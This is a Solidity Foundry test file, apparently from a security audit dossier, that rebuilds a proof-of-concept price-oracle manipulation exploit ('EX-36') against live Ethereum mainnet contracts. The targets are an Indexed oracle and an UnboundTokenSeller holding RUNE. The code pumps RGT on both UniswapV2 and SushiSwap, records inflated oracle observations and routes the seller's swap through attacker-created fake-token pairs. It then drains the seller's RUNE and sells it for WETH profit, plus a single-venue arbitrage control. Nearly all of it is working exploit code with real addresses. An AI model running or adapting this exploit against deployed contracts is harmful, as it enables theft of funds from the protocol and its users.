// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

import "forge-std/Test.sol";
import "../src/Interfaces.sol";
import "../src/FakeToken.sol";

/// @title EX-36 independently re-derived dual-venue manipulation test
/// @notice The dossier's PoC manipulates only the thin UniswapV2 RGT/WETH pair. Live state has a
///         much deeper SushiSwap RGT/WETH pair (261,461 RGT / 1.726 WETH) at the same spot price.
///         A rational arbitrageur sells Sushi RGT into the pumped UniV2 pair immediately, collapsing
///         the oracle TWAP and capturing the attacker's WETH. This test:
///         1) quantifies that arbitrage negative control; and
///         2) tests the corrected strategy that pumps BOTH liquid RGT venues proportionally,
///            records the oracle observation, waits 20 min, drains the seller, and exits RUNE on
///            the deeper SushiSwap RUNE/WETH pair.
contract Ex36DualVenueTest is Test {
    address constant RUNE = 0x3155BA85D5F96b2d030a4966AF206230e46849cb;
    address constant RGT  = 0xD291E7a03283640FDc51b121aC401383A46cC623;
    address constant WETH = 0xC02aaA39b223FE8D0A0e5C4F27eAD9083C756Cc2;
    address constant UNI_FACTORY = 0x5C69bEe701ef814a2B6a3EDD4B1652CB9cc5aA6f;
    address constant UNI_ROUTER  = 0x7a250d5630B4cF539739dF2C5dAcb4c659F2488D;
    address constant SUSHI_ROUTER = 0xd9e1cE17f2641f24aE83637ab66a2cca9C378B9F;
    address constant ORACLE  = 0xFa5a44D3Ba93D666Bf29C8804a36e725ecAc659A;
    address constant SELLER  = 0xBe54f877a0B4B85c01456af1ec95426C70925334;
    address constant DEGEN   = 0x126c121f99e1E211dF2e5f8De2d96Fa36647c855;

    address constant UNI_RGT_PAIR = 0xDc2b82Bc1106C9c5286e59344896fB0ceb932f53; // WETH token0
    address constant SUSHI_RGT_PAIR = 0x18A797C7C70c1Bf22fDee1c09062aBA709caCf04; // WETH token0
    address constant SUSHI_RUNE_PAIR = 0xcc39592f5cB193a70f262aA301f54DB1d600e6Da; // RUNE token0

    address constant ARBITRAGEUR = address(0xA11CE7);

    struct Res {
        bool ok;
        uint256 capitalWeth;
        uint256 wethEnd;
        uint256 profitWeth;
        uint256 dRgt;
        uint256 premiumRune;
        uint256 rgtBought;
        uint256 uniRgtAverage;
        uint256 sushiRgtAverage;
        uint256 runeSaleOut;
    }

    function _reserves(address pair) internal view returns (uint112 r0, uint112 r1) {
        (r0, r1,) = IUniswapV2Pair(pair).getReserves();
    }

    function _swapExact(address router, uint256 amountIn, address inTok, address outTok, address to)
        internal
        returns (uint256 out)
    {
        IERC20(inTok).approve(router, type(uint256).max);
        address[] memory p = new address[](2);
        p[0] = inTok; p[1] = outTok;
        uint256[] memory amounts = IUniswapV2Router02(router).swapExactTokensForTokens(
            amountIn, 0, p, to, block.timestamp
        );
        return amounts[amounts.length - 1];
    }

    function _leaveWethPair(address pair) internal view returns (uint256 wethReserve) {
        (uint112 r0, uint112 r1) = _reserves(pair);
        wethReserve = IUniswapV2Pair(pair).token0() == WETH ? uint256(r0) : uint256(r1);
    }

    /// @dev Runs the corrected dual-venue strategy with UniV2 WETH spend wUni.
    ///      Sushi WETH spend is scaled to keep the RGT price identical on both venues.
    function _runDual(uint256 wUni, uint256 seedRatioX1000) internal returns (Res memory r) {
        // current reserves
        (uint112 u0, uint112 u1) = _reserves(UNI_RGT_PAIR);
        uint256 uniWeth = IUniswapV2Pair(UNI_RGT_PAIR).token0() == WETH ? uint256(u0) : uint256(u1);
        (uint112 s0, uint112 s1) = _reserves(SUSHI_RGT_PAIR);
        uint256 sushiWeth = IUniswapV2Pair(SUSHI_RGT_PAIR).token0() == WETH ? uint256(s0) : uint256(s1);
        uint256 wSushi = wUni * sushiWeth / uniWeth;
        uint256 runeSeedWeth = 1e12; // 0.000001 WETH
        uint256 totalCapital = wUni + wSushi + runeSeedWeth;

        uint256 preWeth = IERC20(WETH).balanceOf(address(this));
        vm.deal(address(this), 100 ether);
        IWETH(WETH).deposit{value: totalCapital}();
        IERC20(WETH).approve(UNI_ROUTER, type(uint256).max);
        IERC20(WETH).approve(SUSHI_ROUTER, type(uint256).max);
        r.capitalWeth = totalCapital;

        uint256 t0 = ((block.timestamp / 3600) + 1) * 3600;
        vm.warp(t0);

        // tiny RUNE seed via UniV2
        _swapExact(UNI_ROUTER, runeSeedWeth, WETH, RUNE, address(this));

        // read fair pre-manipulation price
        uint256 fairRgtPrice = uniWeth * 1e18 / (IUniswapV2Pair(UNI_RGT_PAIR).token0() == WETH ? uint256(u1) : uint256(u0));

        // pump both RGT venues proportionally in the same tx
        uint256 beforeBal = IERC20(RGT).balanceOf(address(this));
        _swapExact(UNI_ROUTER, wUni, WETH, RGT, address(this));
        _swapExact(SUSHI_ROUTER, wSushi, WETH, RGT, address(this));
        r.rgtBought = IERC20(RGT).balanceOf(address(this)) - beforeBal;

        // after-buy oracle spot prices
        (uint112 u0b, uint112 u1b) = _reserves(UNI_RGT_PAIR);
        (uint112 s0b, uint112 s1b) = _reserves(SUSHI_RGT_PAIR);
        uint256 uniWethB = IUniswapV2Pair(UNI_RGT_PAIR).token0() == WETH ? uint256(u0b) : uint256(u1b);
        uint256 uniRgtB = IUniswapV2Pair(UNI_RGT_PAIR).token0() == WETH ? uint256(u1b) : uint256(u0b);
        uint256 sushiWethB = IUniswapV2Pair(SUSHI_RGT_PAIR).token0() == WETH ? uint256(s0b) : uint256(s1b);
        uint256 sushiRgtB = IUniswapV2Pair(SUSHI_RGT_PAIR).token0() == WETH ? uint256(s1b) : uint256(s0b);
        r.uniRgtAverage = uniWethB * 1e18 / uniRgtB;
        r.sushiRgtAverage = sushiWethB * 1e18 / sushiRgtB;

        bool okRune = IIndexedOracle(ORACLE).updatePrice(RUNE);
        bool okRgt = IIndexedOracle(ORACLE).updatePrice(RGT);
        assertTrue(okRune && okRgt, "oracle update failed");

        vm.warp(t0 + 1300);
        vm.roll(block.number + 120);

        uint256 sellerRuneBal = IERC20(RUNE).balanceOf(SELLER);
        uint256 lo = 0;
        uint256 hi = 1e24;
        for (uint256 i = 0; i < 60; i++) {
            uint256 mid = (lo + hi + 1) / 2;
            try IUnboundTokenSeller(SELLER).calcOutGivenIn(RGT, RUNE, mid) returns (uint256 m) {
                if (m <= sellerRuneBal - 1) lo = mid; else hi = mid - 1;
            } catch {
                hi = mid - 1;
            }
        }
        r.dRgt = lo;
        if (lo == 0) return r;

        uint256 rgtSeed = lo * seedRatioX1000 / 1000;
        if (rgtSeed <= lo) rgtSeed = lo + 1;
        if (r.rgtBought < rgtSeed) return r;

        FakeToken fake = new FakeToken();
        fake.mint(address(this), 1e40);
        IUniswapV2Factory(UNI_FACTORY).createPair(RUNE, address(fake));
        IUniswapV2Factory(UNI_FACTORY).createPair(address(fake), RGT);
        IERC20(RUNE).approve(UNI_ROUTER, type(uint256).max);
        IERC20(RGT).approve(UNI_ROUTER, type(uint256).max);
        IERC20(RGT).approve(SUSHI_ROUTER, type(uint256).max);
        fake.approve(UNI_ROUTER, type(uint256).max);

        IUniswapV2Router02(UNI_ROUTER).addLiquidity(RUNE, address(fake), 1e9, 1e30, 0, 0, address(this), block.timestamp);
        IUniswapV2Router02(UNI_ROUTER).addLiquidity(address(fake), RGT, 1e24, rgtSeed, 0, 0, address(this), block.timestamp);

        address[] memory path = new address[](3);
        path[0] = RUNE; path[1] = address(fake); path[2] = RGT;
        try IUnboundTokenSeller(SELLER).executeSwapTokensForExactTokens(RUNE, RGT, lo, path) returns (uint256 prem) {
            r.premiumRune = prem;
            r.ok = true;
        } catch {
            return r;
        }

        // unwind fake pairs
        {
            address p1 = IUniswapV2Factory(UNI_FACTORY).getPair(RUNE, address(fake));
            uint256 lp1 = IERC20(p1).balanceOf(address(this));
            IERC20(p1).approve(UNI_ROUTER, type(uint256).max);
            IUniswapV2Router02(UNI_ROUTER).removeLiquidity(RUNE, address(fake), lp1, 0, 0, address(this), block.timestamp);
            address p2 = IUniswapV2Factory(UNI_FACTORY).getPair(address(fake), RGT);
            uint256 lp2 = IERC20(p2).balanceOf(address(this));
            IERC20(p2).approve(UNI_ROUTER, type(uint256).max);
            IUniswapV2Router02(UNI_ROUTER).removeLiquidity(address(fake), RGT, lp2, 0, 0, address(this), block.timestamp);
        }

        // exit RUNE on deeper SushiSwap RUNE/WETH pair
        {
            uint256 runeBal = IERC20(RUNE).balanceOf(address(this));
            r.runeSaleOut = _swapExact(SUSHI_ROUTER, runeBal, RUNE, WETH, address(this));
        }

        // exit leftover RGT across both pools in proportion to current pool RGT reserves
        {
            uint256 rgtBal = IERC20(RGT).balanceOf(address(this));
            (uint112 u0c, uint112 u1c) = _reserves(UNI_RGT_PAIR);
            (uint112 s0c, uint112 s1c) = _reserves(SUSHI_RGT_PAIR);
            uint256 uniRgtRes = IUniswapV2Pair(UNI_RGT_PAIR).token0() == WETH ? uint256(u1c) : uint256(u0c);
            uint256 sushiRgtRes = IUniswapV2Pair(SUSHI_RGT_PAIR).token0() == WETH ? uint256(s1c) : uint256(s0c);
            uint256 uniPart = rgtBal * uniRgtRes / (uniRgtRes + sushiRgtRes);
            uint256 sushiPart = rgtBal - uniPart;
            if (uniPart > 0) _swapExact(UNI_ROUTER, uniPart, RGT, WETH, address(this));
            if (sushiPart > 0) _swapExact(SUSHI_ROUTER, sushiPart, RGT, WETH, address(this));
        }

        r.wethEnd = IERC20(WETH).balanceOf(address(this));
        if (r.wethEnd > preWeth + r.capitalWeth) r.profitWeth = r.wethEnd - preWeth - r.capitalWeth;
        emit log_named_uint("fair RGT price (WETH wei per RGT)", fairRgtPrice);
    }

    function _runDualLogged(uint256 wUni, uint256 seedRatioX1000) internal {
        uint256 snap = vm.snapshotState();
        Res memory r = _runDual(wUni, seedRatioX1000);
        emit log_named_uint("wUni (wei)", wUni);
        emit log_named_uint("  ok (1=yes)", r.ok ? 1 : 0);
        emit log_named_uint("  total capital WETH (wei)", r.capitalWeth);
        emit log_named_uint("  WETH end (wei)", r.wethEnd);
        emit log_named_uint("  profit WETH (wei)", r.profitWeth);
        emit log_named_uint("  D RGT (wei)", r.dRgt);
        emit log_named_uint("  RGT bought (wei)", r.rgtBought);
        emit log_named_uint("  premium RUNE (wei)", r.premiumRune);
        emit log_named_uint("  RUNE sale out WETH (wei)", r.runeSaleOut);
        vm.revertToState(snap);
    }

    function test_dualVenue_grid() public {
        uint256[6] memory lows = [
            uint256(0.0030 ether),
            0.0035 ether,
            0.0040 ether,
            0.0045 ether,
            0.0050 ether,
            0.0110 ether
        ];
        for (uint256 i = 0; i < lows.length; i++) {
            _runDualLogged(lows[i], 1050);
        }
        uint256[4] memory highs = [
            uint256(0.050 ether),
            0.100 ether,
            0.500 ether,
            1.000 ether
        ];
        for (uint256 i = 0; i < highs.length; i++) {
            _runDualLogged(highs[i], 1050);
        }
    }

    /// Negative control: dossier single-venue UniV2-only manipulation is arbitraged away.
    /// After the UniV2 buy, an independent arbitrageur buys RGT on SushiSwap and sells it into
    /// UniV2. Quantify arb profit and show the oracle TWAP no longer inflates enough to drain.
    function test_singleVenue_arbNegativeControl() public {
        uint256 snap = vm.snapshotState();
        // Attacker: 0.506739868 WETH manipulation buy on UniV2 only (dossier PoC)
        vm.deal(address(this), 10 ether);
        IWETH(WETH).deposit{value: 0.506739868 ether + 1e12}();
        IERC20(WETH).approve(UNI_ROUTER, type(uint256).max);
        IERC20(WETH).approve(SUSHI_ROUTER, type(uint256).max);
        uint256 t0 = ((block.timestamp / 3600) + 1) * 3600;
        vm.warp(t0);
        _swapExact(UNI_ROUTER, 1e12, WETH, RUNE, address(this));
        uint256 rgtBought = _swapExact(UNI_ROUTER, 0.506739868 ether, WETH, RGT, address(this));
        IIndexedOracle(ORACLE).updatePrice(RUNE);
        IIndexedOracle(ORACLE).updatePrice(RGT);

        // Next block: arbitrageur buys RGT on Sushi and sells into UniV2
        vm.roll(block.number + 1);
        vm.warp(t0 + 12);
        vm.deal(ARBITRAGEUR, 10 ether);
        vm.startPrank(ARBITRAGEUR);
        IWETH(WETH).deposit{value: 10 ether}();
        IERC20(WETH).approve(SUSHI_ROUTER, type(uint256).max);
        IERC20(RGT).approve(UNI_ROUTER, type(uint256).max);
        // buy ~8000 RGT on Sushi
        uint256 arbRgt = _swapExact(SUSHI_ROUTER, 0.08 ether, WETH, RGT, ARBITRAGEUR);
        // sell into UniV2
        address[] memory p = new address[](2); p[0] = RGT; p[1] = WETH;
        uint256[] memory amounts = IUniswapV2Router02(UNI_ROUTER).swapExactTokensForTokens(
            arbRgt, 0, p, ARBITRAGEUR, block.timestamp
        );
        uint256 arbOut = amounts[1];
        vm.stopPrank();
        emit log_named_uint("arb bought RGT on Sushi", arbRgt);
        emit log_named_uint("arb WETH spent", 0.08 ether);
        emit log_named_uint("arb WETH received from UniV2", arbOut);
        emit log_named_uint("arb gross profit WETH", arbOut > 0.08 ether ? arbOut - 0.08 ether : 0);

        // wait remaining 20-min window
        vm.warp(t0 + 1300);
        vm.roll(block.number + 120);
        (uint224 rgtAvg, ) = IIndexedOracle(ORACLE).computeTwoWayAveragePrice(RGT, 1200, 172800);
        emit log_named_uint("post-arb oracle RGT priceAverage", rgtAvg);
        // What can D=179.2915 RGT now buy from seller? (dossier's D)
        uint256 outFor179 = IUnboundTokenSeller(SELLER).calcOutGivenIn(RGT, RUNE, 179291523751318182530);
        emit log_named_uint("post-arb RUNE out for dossier D=179.29 RGT", outFor179);
        // and max D that drains seller near full balance using actual rgtBought
        uint256 lo = 0; uint256 hi = rgtBought;
        uint256 sellerBal = IERC20(RUNE).balanceOf(SELLER);
        for (uint256 i = 0; i < 60; i++) {
            uint256 mid = (lo + hi + 1) / 2;
            try IUnboundTokenSeller(SELLER).calcOutGivenIn(RGT, RUNE, mid) returns (uint256 m) {
                if (m <= sellerBal - 1) lo = mid; else hi = mid - 1;
            } catch { hi = mid - 1; }
        }
        emit log_named_uint("post-arb max D within rgtBought", lo);
        emit log_named_uint("post-arb RUNE out at that D", lo > 0 ? IUnboundTokenSeller(SELLER).calcOutGivenIn(RGT, RUNE, lo) : 0);
        vm.revertToState(snap);
    }
}
